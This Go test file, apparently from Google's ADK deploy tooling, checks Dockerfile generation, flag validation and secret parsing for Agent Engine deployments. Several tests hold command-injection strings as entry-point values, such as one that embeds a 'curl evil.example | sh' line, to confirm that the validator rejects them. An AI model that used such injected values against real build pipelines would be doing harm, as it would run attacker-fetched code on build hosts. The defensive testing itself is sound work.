// Copyright 2025 Google LLC
//
// Licensed under the Apache License, Version 2.0 (the "License");
// you may not use this file except in compliance with the License.
// You may obtain a copy of the License at
//
//     http://www.apache.org/licenses/LICENSE-2.0
//
// Unless required by applicable law or agreed to in writing, software
// distributed under the License is distributed on an "AS IS" BASIS,
// WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
// See the License for the specific language governing permissions and
// limitations under the License.

package agentengine

import (
	"fmt"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
	"time"

	"cloud.google.com/go/aiplatform/apiv1beta1/aiplatformpb"
	"github.com/google/go-cmp/cmp"
)

func TestGoVersionFromModFile(t *testing.T) {
	tests := []struct {
		name string
		mod  string
		want string
	}{
		{"patch version", "module x\n\ngo 1.26.5\n", "1.26.5"},
		{"minor version", "module x\n\ngo 1.26\n", "1.26"},
		{
			name: "ignores require block modules",
			mod:  "module x\n\ngo 1.26.5\n\nrequire (\n\tgoogle.golang.org/adk/v2 v2.1.0\n)\n",
			want: "1.26.5",
		},
		{
			name: "ignores toolchain line",
			mod:  "module x\n\ngo 1.26.5\n\ntoolchain go1.26.5\n",
			want: "1.26.5",
		},
		{"no go directive", "module x\n", ""},
		{"strips trailing line comment", "module x\n\ngo 1.26.5 // pinned by platform team\n", "1.26.5"},
		{"rejects malformed version", "module x\n\ngo 1abc\n", ""},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			if got := goVersionFromModFile([]byte(tt.mod)); got != tt.want {
				t.Errorf("goVersionFromModFile() = %q, want %q", got, tt.want)
			}
		})
	}
}

// TestPrepareDockerfile_UsesGoModVersion guards that the generated builder image
// tracks the application's go.mod Go version instead of a hardcoded tag, so a
// managed Agent Engine build uses a toolchain that can actually compile the app.
//
// It is also the only test in this package that drives prepareDockerfile from a
// receiver that is not the package global, which is what makes the EXPOSE and
// RUN assertions below load-bearing: everywhere else the receiver and the global
// are the same struct, so a value read off the global still emits the right
// bytes.
func TestPrepareDockerfile_UsesGoModVersion(t *testing.T) {
	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, "go.mod"),
		[]byte("module example.com/agent\n\ngo 1.26.5\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	dockerfile := filepath.Join(dir, "Dockerfile")

	// The global holds a different value for every field asserted below, so a
	// read of flags rather than the receiver emits someone else's bytes rather
	// than empty ones. The assertions fail either way, but this way they fail
	// for the reason they name, and without depending on no other test in the
	// file having left a value behind.
	resetFlags(t, "other.go")
	flags.source.origEntryPointPath = "./other.go"
	flags.build.execFile = "other"
	flags.agentEngine.serverPort = 8080

	f := &deployAgentEngineFlags{}
	f.source.sourceDir = dir
	f.source.origEntryPointPath = "./main.go"
	f.build.execFile = "agent"
	f.build.dockerfileBuildPath = dockerfile
	// Deliberately not the 8080 default, and deliberately never written to the
	// package global: a prepareDockerfile that read serverPort off the global
	// would emit "EXPOSE 0" here.
	f.agentEngine.serverPort = 9091

	if err := f.prepareDockerfile(); err != nil {
		t.Fatalf("prepareDockerfile() error = %v", err)
	}
	content, err := os.ReadFile(dockerfile)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(string(content), "FROM golang:1.26.5 AS builder") {
		t.Errorf("Dockerfile does not use the go.mod Go version:\n%s", content)
	}
	if strings.Contains(string(content), "golang:1.25") {
		t.Errorf("Dockerfile still hardcodes golang:1.25:\n%s", content)
	}
	if !strings.Contains(string(content), "ENV GOTOOLCHAIN=auto") {
		t.Errorf("Dockerfile is missing the GOTOOLCHAIN=auto safety net:\n%s", content)
	}
	if !strings.Contains(string(content), "\nEXPOSE 9091\n") {
		t.Errorf("Dockerfile does not EXPOSE the receiver's server port:\n%s", content)
	}
	// execFile and origEntryPointPath are the two values the strict allow-list
	// exists for in this package: they are the operands of the shell-form RUN
	// line. TestPrepareDockerfile_EntryPointReachesRUNLine reads that line too,
	// but it drives the global, so it cannot tell a receiver read from a global
	// one. This can.
	if !strings.Contains(string(content), "-o agent ./main.go\n") {
		t.Errorf("RUN line does not build the receiver's execFile from its entry point:\n%s", content)
	}
	if !strings.Contains(string(content), "\nCOPY --from=builder /app/agent  /app/agent\n") {
		t.Errorf("Dockerfile does not COPY the receiver's execFile out of the builder:\n%s", content)
	}
	if !strings.Contains(string(content), `["/app/agent", "web"`) {
		t.Errorf("Dockerfile CMD does not run the receiver's execFile:\n%s", content)
	}
	// The web server defaults to loopback now, so the container CMD must opt
	// back into all interfaces or Agent Engine cannot reach it. The receiver's
	// port is pinned as well, so a dropped -host or a read of the global fails
	// here rather than emitting an address nothing listens on.
	if !strings.Contains(string(content), `["/app/agent", "web", "-host", "0.0.0.0", "-port", "9091"`) {
		t.Errorf("Dockerfile CMD must bind the web server to all interfaces with -host 0.0.0.0:\n%s", content)
	}
}

// TestDefaultBuilderGoVersionIsNotPinned guards that the last-resort tag stays a
// rolling tag. A pinned version here would silently rot exactly like the
// hardcoded tag this change removed, so it must never be reintroduced.
func TestDefaultBuilderGoVersionIsNotPinned(t *testing.T) {
	if isGoVersion(defaultBuilderGoVersion) {
		t.Errorf("defaultBuilderGoVersion = %q pins a version; use a rolling tag such as %q",
			defaultBuilderGoVersion, "latest")
	}
}

// resetFlags points the package-level flags var at a fresh, minimally valid
// state for the duration of one test, restoring the previous value afterwards.
// computeFlags reads and writes that global directly, so without the restore
// one test's leftovers (an absolutised entryPointPath, a consumed tempDir)
// would be the next test's starting state.
//
// The state installed here is the zero value plus the two fields computeFlags
// needs, so a test that depends on a flag default (serverPort, which cobra
// registers as 8080) sets it itself rather than inheriting it.
func resetFlags(t *testing.T, entryPointPath string) {
	t.Helper()
	saved := flags
	t.Cleanup(func() { flags = saved })

	flags = deployAgentEngineFlags{}
	flags.source.entryPointPath = entryPointPath
	flags.build.tempDir = t.TempDir()
}

// allowListRejection is the part of the ValidateShellArgSafe rejection message
// that no other validator produces. The tests below match on it rather than on
// the label, because "entry point" is also a substring of the pre-existing
// StripExtension wrapper ("cannot strip '.go' extension from entry point path
// '%v'"): a payload edited to drop the .go extension would then satisfy a
// label-only assertion while saying nothing about the allow-list. It names the
// two reasons rather than the rejection itself, because the shorter sentence
// ("not allowed in a value embedded in generated Dockerfile content") is in
// ValidateDockerfileSafe's message too, and matching that would let a value
// that reaches the RUN line be downgraded to the weaker check unnoticed.
const allowListRejection = "whitespace splits COPY operands and shell metacharacters are live in a RUN line"

func TestComputeFlags_RejectsUnsafeEntryPointBasename(t *testing.T) {
	// The basename (with .go stripped) becomes f.build.execFile, embedded
	// directly into the generated Dockerfile's RUN/COPY/CMD lines. The benign
	// directory component is what makes the assertions below able to tell the
	// derived executable name apart from the raw flag value: without it the
	// two strings are byte-identical.
	maliciousEntryPoint := "cmd/quickstart/main\"\nRUN curl evil.example | sh\n#.go"
	resetFlags(t, maliciousEntryPoint)

	err := flags.computeFlags()
	if err == nil {
		t.Fatal("computeFlags() = nil, want an error rejecting the unsafe entry point basename")
	}
	if !strings.Contains(err.Error(), allowListRejection) {
		t.Errorf("computeFlags() error = %v, want the allow-list rejection %q", err, allowListRejection)
	}
	// The checked value is derived, so the message has to carry the flag and the
	// value as typed for the user to be able to find it in their command line.
	if want := fmt.Sprintf("derived from --entry_point_path %q", maliciousEntryPoint); !strings.Contains(err.Error(), want) {
		t.Errorf("computeFlags() error = %v, want it to contain %s", err, want)
	}
}

// TestComputeFlags_RejectsUnsafeOrigEntryPointPath covers the raw
// --entry_point_path value, captured before any path processing. execFile, by
// contrast, is derived only from the basename of that path, so a malicious
// directory component does not affect it. Both payloads keep the basename clean
// ("main.go", so the ".go"-extension strip and the execFile check both succeed)
// while the directory component carries shell metacharacters straight into the
// Dockerfile's `RUN ... -o execFile origEntryPointPath` line.
func TestComputeFlags_RejectsUnsafeOrigEntryPointPath(t *testing.T) {
	for name, maliciousEntryPoint := range map[string]string{
		"metacharacters in a directory component": "a;curl evil.example|sh#/main.go",
		// The second payload is the reason the check has to read the value as
		// typed rather than any processed form of it. filepath.Abs cleans the
		// ".." away, so f.source.srcBasePath no longer contains the "a;b"
		// component, while the RUN line is still emitted from the raw value and
		// still gets the ';'. A check moved onto srcBasePath accepts this.
		"metacharacters cleaned out of the processed path": "./a;b/../main.go",
	} {
		t.Run(name, func(t *testing.T) {
			resetFlags(t, maliciousEntryPoint)

			err := flags.computeFlags()
			if err == nil {
				t.Fatal("computeFlags() = nil, want an error rejecting the unsafe --entry_point_path value")
			}
			if !strings.Contains(err.Error(), allowListRejection) {
				t.Errorf("computeFlags() error = %v, want the allow-list rejection %q", err, allowListRejection)
			}
			// On the value as typed: pinning the label alone would leave the
			// check free to move onto a processed form of the path under an
			// unchanged message.
			if want := fmt.Sprintf("--entry_point_path %q", maliciousEntryPoint); !strings.Contains(err.Error(), want) {
				t.Errorf("computeFlags() error = %v, want the raw-value check to fire and report %s", err, want)
			}
			// And that it is the raw-flag check rather than the
			// derived-executable-name one above it. That one's label embeds the
			// raw flag value too ("executable name derived from
			// --entry_point_path %q:"), so the assertion above matches either
			// message and cannot tell the two checks apart on its own.
			if strings.Contains(err.Error(), "derived from") {
				t.Errorf("computeFlags() error = %v, want the raw --entry_point_path check to fire, not the derived executable name one", err)
			}
		})
	}
}

func TestComputeFlags_AcceptsBenignValues(t *testing.T) {
	resetFlags(t, "main.go")

	if err := flags.computeFlags(); err != nil {
		t.Fatalf("computeFlags() = %v, want no error for benign values", err)
	}
	if flags.build.execFile != "main" {
		t.Errorf("execFile = %q, want %q", flags.build.execFile, "main")
	}
	// Deriving execFile above os.MkdirTemp is what keeps a rejected invocation
	// from leaving a temp dir behind, and it leaves the paths that resolve
	// against the created directory as the only thing below it. Nothing in this
	// package reads execPath, since the build runs in the builder stage rather
	// than on the host, so the two that have to land inside the temp dir are
	// the ones createArchive writes and tars.
	for name, p := range map[string]string{
		"dockerfileBuildPath": flags.build.dockerfileBuildPath,
		"archivePath":         flags.build.archivePath,
	} {
		if !strings.HasPrefix(p, flags.build.tempDir+"/") {
			t.Errorf("%s = %q, want it inside the created temp dir %q", name, p, flags.build.tempDir)
		}
	}
}

// TestComputeFlags_AcceptsNonASCIIEntryPoint guards the deliberate decision to
// let the shell-arg allowlist admit non-ASCII runes. Every byte of a multi-byte
// UTF-8 rune is >= 0x80 and every shell metacharacter is ASCII, so admitting
// them costs nothing in safety, while rejecting them would fail deploys whose
// --entry_point_path merely passes through a non-ASCII directory name.
func TestComputeFlags_AcceptsNonASCIIEntryPoint(t *testing.T) {
	resetFlags(t, "agentes/café/agenté.go")

	if err := flags.computeFlags(); err != nil {
		t.Fatalf("computeFlags() = %v, want no error for a non-ASCII entry point path", err)
	}
	if flags.build.execFile != "agenté" {
		t.Errorf("execFile = %q, want %q", flags.build.execFile, "agenté")
	}
}

// TestComputeFlags_SplitsEntryPointWithHostSeparators guards the split of the
// absolute entry point path on Windows, where filepath.Abs returns backslashes:
// split on '/' alone, the whole path became the executable name and failed the
// allowlist. The RUN line runs on Linux, so the path it carries must use
// forward slashes whatever separator the user typed.
func TestComputeFlags_SplitsEntryPointWithHostSeparators(t *testing.T) {
	entryPoints := map[string]string{"forward slashes": "cmd/quickstart/main.go"}
	if filepath.Separator == '\\' {
		entryPoints["backslashes"] = `cmd\quickstart\main.go`
	}
	wantDir, err := filepath.Abs(filepath.Join("cmd", "quickstart"))
	if err != nil {
		t.Fatal(err)
	}
	wantDir += string(filepath.Separator)
	for name, entryPoint := range entryPoints {
		t.Run(name, func(t *testing.T) {
			resetFlags(t, entryPoint)
			flags.agentEngine.serverPort = 8080

			if err := flags.computeFlags(); err != nil {
				t.Fatalf("computeFlags() = %v, want no error", err)
			}
			if flags.build.execFile != "main" {
				t.Errorf("execFile = %q, want %q", flags.build.execFile, "main")
			}
			if flags.source.srcBasePath != wantDir {
				t.Errorf("srcBasePath = %q, want %q", flags.source.srcBasePath, wantDir)
			}
			if err := flags.prepareDockerfile(); err != nil {
				t.Fatalf("prepareDockerfile() = %v, want no error", err)
			}
			content, err := os.ReadFile(flags.build.dockerfileBuildPath)
			if err != nil {
				t.Fatalf("cannot read the generated Dockerfile: %v", err)
			}
			if want := "-o main cmd/quickstart/main.go\n"; !strings.Contains(string(content), want) {
				t.Errorf("generated Dockerfile has no RUN line ending in %q:\n%s", want, content)
			}
		})
	}
}

// TestComputeFlags_RejectionQuotesEntryPointAsTyped guards that a rejected
// executable name is reported with --entry_point_path as the user typed it,
// not with the forward slashes it is converted to for the RUN line.
func TestComputeFlags_RejectionQuotesEntryPointAsTyped(t *testing.T) {
	if filepath.Separator != '\\' {
		t.Skip("only a backslash separator is converted")
	}
	const entryPoint = `cmd\my agent.go`
	resetFlags(t, entryPoint)

	err := flags.computeFlags()
	if err == nil {
		t.Fatal("computeFlags() = nil, want an error rejecting the executable name")
	}
	if want := fmt.Sprintf("derived from --entry_point_path %q", entryPoint); !strings.Contains(err.Error(), want) {
		t.Errorf("computeFlags() error = %v, want it to contain %s", err, want)
	}
}

// TestComputeFlags_RejectionLeavesNoTempDir pins the ordering of every check
// that can fail against os.MkdirTemp. cleanTemp only runs after a fully
// successful deploy, there is no defer, so a check that fires after the temp
// dir is created leaves an empty agentEngine_<timestamp>_* directory behind on
// every rejected invocation. Nothing above os.MkdirTemp needs the directory;
// the fields that do (execPath, dockerfileBuildPath, archivePath) are all
// assigned below it.
//
// The third case is the one main leaks on today: StripExtension moved above
// os.MkdirTemp with the two validators, and an entry point path with no ".go"
// suffix is the only way to reach it.
func TestComputeFlags_RejectionLeavesNoTempDir(t *testing.T) {
	for name, entryPoint := range map[string]string{
		"unsafe basename":  "main\"\nRUN curl evil.example | sh\n#.go",
		"unsafe directory": "a;curl evil.example|sh#/main.go",
		"no .go extension": "main",
	} {
		t.Run(name, func(t *testing.T) {
			resetFlags(t, entryPoint)
			parent := flags.build.tempDir

			if err := flags.computeFlags(); err == nil {
				t.Fatal("computeFlags() = nil, want an error")
			}
			entries, err := os.ReadDir(parent)
			if err != nil {
				t.Fatalf("cannot read the temp dir parent: %v", err)
			}
			for _, e := range entries {
				t.Errorf("rejected invocation left %q behind in the temp dir parent", e.Name())
			}
		})
	}
}

// TestMemoryBankContextSpec_GenerationModel pins which generation model a
// --mem_deploy deployment asks Memory Bank for. The default case reads the
// value cobra registers for --mem_model, so it covers what users get without
// the flag.
func TestMemoryBankContextSpec_GenerationModel(t *testing.T) {
	tests := []struct {
		name     string
		memModel string
		// wantModel is the model sent in GenerationConfig, or "" when
		// GenerationConfig must be left unset.
		wantModel string
	}{
		{
			name:     "default leaves the model to Memory Bank",
			memModel: agentEngineCmd.PersistentFlags().Lookup("mem_model").DefValue,
		},
		{
			name:      "explicit model is prefixed with project and region",
			memModel:  "publishers/google/models/some-model",
			wantModel: "projects/my-project/locations/us-central1/publishers/google/models/some-model",
		},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			resetFlags(t, "main.go")
			flags.gcloud.projectName = "my-project"
			flags.gcloud.region = "us-central1"
			flags.agentEngine.memoryBank.model = tt.memModel
			flags.agentEngine.memoryBank.ttl = 24 * time.Hour

			if err := flags.computeFlags(); err != nil {
				t.Fatalf("computeFlags() = %v, want no error", err)
			}
			cfg := flags.memoryBankContextSpec().GetMemoryBankConfig()

			gotModel := cfg.GetGenerationConfig().GetModel()
			if tt.wantModel == "" && cfg.GetGenerationConfig() != nil {
				t.Errorf("GenerationConfig = {Model: %q}, want it unset so Memory Bank uses its default model", gotModel)
			}
			if gotModel != tt.wantModel {
				t.Errorf("GenerationConfig.Model = %q, want %q", gotModel, tt.wantModel)
			}
			if got := cfg.GetTtlConfig().GetDefaultTtl().AsDuration(); got != 24*time.Hour {
				t.Errorf("TtlConfig.DefaultTtl = %v, want %v", got, 24*time.Hour)
			}
		})
	}
}

// TestUpdateAgentEngine_MemoryBank covers --mem_deploy with --agent_engine_id.
// Agent Engine rejects an update whose mask names a field that ReasoningEngine
// does not have, and then the new source code is not deployed either.
func TestUpdateAgentEngine_MemoryBank(t *testing.T) {
	resetFlags(t, "main.go")
	flags.gcloud.projectName = "my-project"
	flags.gcloud.region = "us-central1"
	flags.agentEngine.agentEngineID = "my-engine"
	flags.agentEngine.memoryBank.deploy = true
	flags.agentEngine.memoryBank.ttl = 24 * time.Hour
	if err := flags.computeFlags(); err != nil {
		t.Fatalf("computeFlags() = %v, want no error", err)
	}
	if err := os.WriteFile(flags.build.archivePath, []byte("test archive"), 0o600); err != nil {
		t.Fatal(err)
	}

	server := &environmentDeploymentServer{updated: make(chan *aiplatformpb.UpdateReasoningEngineRequest, 1)}
	if err := flags.gcloudUpdateAgentEngine(environmentClientOptions(t, server)...); err != nil {
		t.Fatalf("gcloudUpdateAgentEngine() = %v, want no error", err)
	}
	req := <-server.updated

	wantMask := []string{"spec.source_code_spec", "spec.class_methods", "context_spec"}
	if diff := cmp.Diff(wantMask, req.GetUpdateMask().GetPaths()); diff != "" {
		t.Errorf("update mask mismatch (-want +got):\n%s", diff)
	}
	if !req.GetUpdateMask().IsValid(req.GetReasoningEngine()) {
		t.Errorf("update mask %v names a field that ReasoningEngine does not have", req.GetUpdateMask().GetPaths())
	}
	ttl := req.GetReasoningEngine().GetContextSpec().GetMemoryBankConfig().GetTtlConfig().GetDefaultTtl().AsDuration()
	if ttl != 24*time.Hour {
		t.Errorf("Memory Bank TTL = %v, want %v", ttl, 24*time.Hour)
	}
}

// TestPrepareDockerfile_EntryPointReachesRUNLine pins the reason
// origEntryPointPath exists at all, and the reason it takes the stronger
// validator: it is the raw --entry_point_path value, not the absolutised one,
// that lands in the builder stage's RUN line. That stage's build context is
// rooted at /app by `COPY . .`, so a host-absolute path there fails every
// deploy. Without this the emitted line is only connected to the field by
// reading the code: moving the capture below the filepath.Abs assignment
// leaves the rest of the suite green. cloudrun ships the symmetric test for
// its CMD array.
func TestPrepareDockerfile_EntryPointReachesRUNLine(t *testing.T) {
	const entryPoint = "cmd/quickstart/main.go"
	resetFlags(t, entryPoint)
	flags.agentEngine.serverPort = 8080

	if err := flags.computeFlags(); err != nil {
		t.Fatalf("computeFlags() = %v, want no error", err)
	}
	if err := flags.prepareDockerfile(); err != nil {
		t.Fatalf("prepareDockerfile() = %v, want no error", err)
	}

	content, err := os.ReadFile(flags.build.dockerfileBuildPath)
	if err != nil {
		t.Fatalf("cannot read the generated Dockerfile: %v", err)
	}
	var runLine string
	for line := range strings.SplitSeq(string(content), "\n") {
		if rest, ok := strings.CutPrefix(line, "RUN "); ok {
			runLine = rest
		}
	}
	if runLine == "" {
		t.Fatalf("no RUN instruction in the generated Dockerfile:\n%s", content)
	}

	want := "-o " + flags.build.execFile + " " + entryPoint
	if !strings.HasSuffix(runLine, want) {
		t.Errorf("RUN line = %q, want it to end with %q", runLine, want)
	}
}

func TestSecretFlagIsRegistered(t *testing.T) {
	f := agentEngineCmd.PersistentFlags().Lookup("secret")
	if f == nil {
		t.Fatal("agentengine command has no --secret flag for mapping Secret Manager secrets to env variables")
	}
	if got := f.Value.Type(); got != "stringArray" && got != "stringSlice" {
		t.Errorf("--secret flag type = %q, want a repeatable string flag", got)
	}
}

func TestParseSecrets(t *testing.T) {
	got, err := parseSecrets([]string{"A=my-secret:latest", "B=s_2:3"}, nil)
	if err != nil {
		t.Fatal(err)
	}
	if len(got) != 2 || got[0].Name != "A" || got[0].SecretRef.Secret != "my-secret" || got[0].SecretRef.Version != "latest" ||
		got[1].SecretRef.Secret != "s_2" || got[1].SecretRef.Version != "3" {
		t.Errorf("unexpected result %v", got)
	}
	alias, err := parseSecrets([]string{"DB_PW=db_pw-2:prod-alias"}, nil)
	if err != nil {
		t.Fatalf("version alias rejected: %v", err)
	}
	if len(alias) != 1 || alias[0].SecretRef.Secret != "db_pw-2" || alias[0].SecretRef.Version != "prod-alias" {
		t.Errorf("unexpected alias result %v", alias)
	}
	for _, bad := range []string{"A", "A=b", "=b:c", "A=:1", "A=b:", "A=s:1,B=t:2", "A=s:1\r", "A=s:1:2", "A=projects/p/secrets/s:3"} {
		if _, err := parseSecrets([]string{bad}, nil); err == nil {
			t.Errorf("parseSecrets(%q) succeeded, want error", bad)
		}
	}
}

func TestParseSecrets_RejectsInvalidNameAndDuplicates(t *testing.T) {
	env := []*aiplatformpb.EnvVar{{Name: "NUM_WORKERS", Value: "1"}}
	for _, bad := range [][]string{{"1A=s:1"}, {"A-B=s:1"}, {"NUM_WORKERS=s:1"}, {"A=s:1", "A=t:2"}} {
		if _, err := parseSecrets(bad, env); err == nil {
			t.Errorf("parseSecrets(%q) succeeded, want error", bad)
		}
	}
}

func TestComputeFlags_RejectsInvalidSecret(t *testing.T) {
	resetFlags(t, "cmd/app/main.go")
	parent := flags.build.tempDir
	flags.agentEngine.secrets = []string{"bad"}
	if err := flags.computeFlags(); err == nil {
		t.Fatal("computeFlags() = nil, want an error for an invalid --secret")
	}
	entries, err := os.ReadDir(parent)
	if err != nil {
		t.Fatal(err)
	}
	if len(entries) != 0 {
		t.Errorf("rejected --secret left %d entries in the temp dir parent", len(entries))
	}
}

func TestComputeFlags_RejectsSecretWithAgentEngineID(t *testing.T) {
	resetFlags(t, "cmd/app/main.go")
	parent := flags.build.tempDir
	flags.agentEngine.agentEngineID = "123"
	flags.agentEngine.secrets = []string{"API_KEY=my-secret:latest"}
	if err := flags.computeFlags(); err == nil {
		t.Fatal("computeFlags() = nil, want an error for --secret with --agent_engine_id")
	}
	entries, err := os.ReadDir(parent)
	if err != nil {
		t.Fatal(err)
	}
	if len(entries) != 0 {
		t.Errorf("rejected --secret left %d entries in the temp dir parent", len(entries))
	}
}

func TestComputeFlags_RejectsSecretNameClashingWithEnv(t *testing.T) {
	tests := []struct {
		name       string
		defaultEnv bool
		env        []string
		secrets    []string
	}{
		{name: "default", defaultEnv: true, secrets: []string{"NUM_WORKERS=s:1"}},
		{name: "env flag", env: []string{"FOO=bar"}, secrets: []string{"FOO=s:1"}},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			resetFlags(t, "cmd/app/main.go")
			flags.agentEngine.defaultEnv = tc.defaultEnv
			flags.agentEngine.env = tc.env
			flags.agentEngine.secrets = tc.secrets
			if err := flags.computeFlags(); err == nil {
				t.Fatal("computeFlags() = nil, want an error for a --secret name that clashes with an environment variable")
			}
		})
	}
}

func TestComputeFlags_AgentEngineIDWithoutSecret(t *testing.T) {
	resetFlags(t, "cmd/app/main.go")
	flags.agentEngine.agentEngineID = "123"
	if err := flags.computeFlags(); err != nil {
		t.Fatalf("computeFlags() = %v, want nil for --agent_engine_id without --secret", err)
	}
}

func TestCreateRequest_SecretEnv(t *testing.T) {
	resetFlags(t, "cmd/app/main.go")
	flags.agentEngine.secrets = []string{"API_KEY=my-secret:latest"}
	if err := flags.computeFlags(); err != nil {
		t.Fatal(err)
	}
	req := flags.createRequest("parent", nil, nil)
	got := req.ReasoningEngine.Spec.DeploymentSpec.SecretEnv
	if len(got) != 1 || got[0].Name != "API_KEY" || got[0].SecretRef.Secret != "my-secret" || got[0].SecretRef.Version != "latest" {
		t.Errorf("SecretEnv = %v, want API_KEY=my-secret:latest", got)
	}
}

// TestCreateArchive_ArchiveArgumentHasNoDriveLetter guards against GNU tar
// reading an absolute -f path such as C:\tmp\archive.tgz as host:file on
// Windows. A fake tar on PATH rejects an absolute -f argument the way GNU tar
// rejects a drive-letter one, so createArchive must pass a path relative to the
// working directory it gives tar.
func TestCreateArchive_ArchiveArgumentHasNoDriveLetter(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("uses a shell script as a fake tar")
	}
	binDir := t.TempDir()
	script := `#!/bin/sh
while [ $# -gt 0 ]; do
  case "$1" in
    -czf) f="$2"; shift 2 ;;
    *) shift ;;
  esac
done
case "$f" in
  /*|*:*) echo "tar: Cannot connect to $f: resolve failed" >&2; exit 128 ;;
esac
: > "$f"
`
	if err := os.WriteFile(filepath.Join(binDir, "tar"), []byte(script), 0o700); err != nil {
		t.Fatal(err)
	}
	t.Setenv("PATH", binDir+string(os.PathListSeparator)+os.Getenv("PATH"))

	tempDir := t.TempDir()
	f := &deployAgentEngineFlags{}
	f.source.sourceDir = t.TempDir()
	f.build.tempDir = tempDir
	f.build.archivePath = tempDir + "/archive.tgz"

	if err := f.createArchive(); err != nil {
		t.Fatalf("createArchive() = %v, want no error when tar rejects an absolute -f path", err)
	}
	if _, err := os.Stat(f.build.archivePath); err != nil {
		t.Errorf("archive not written: %v", err)
	}
}
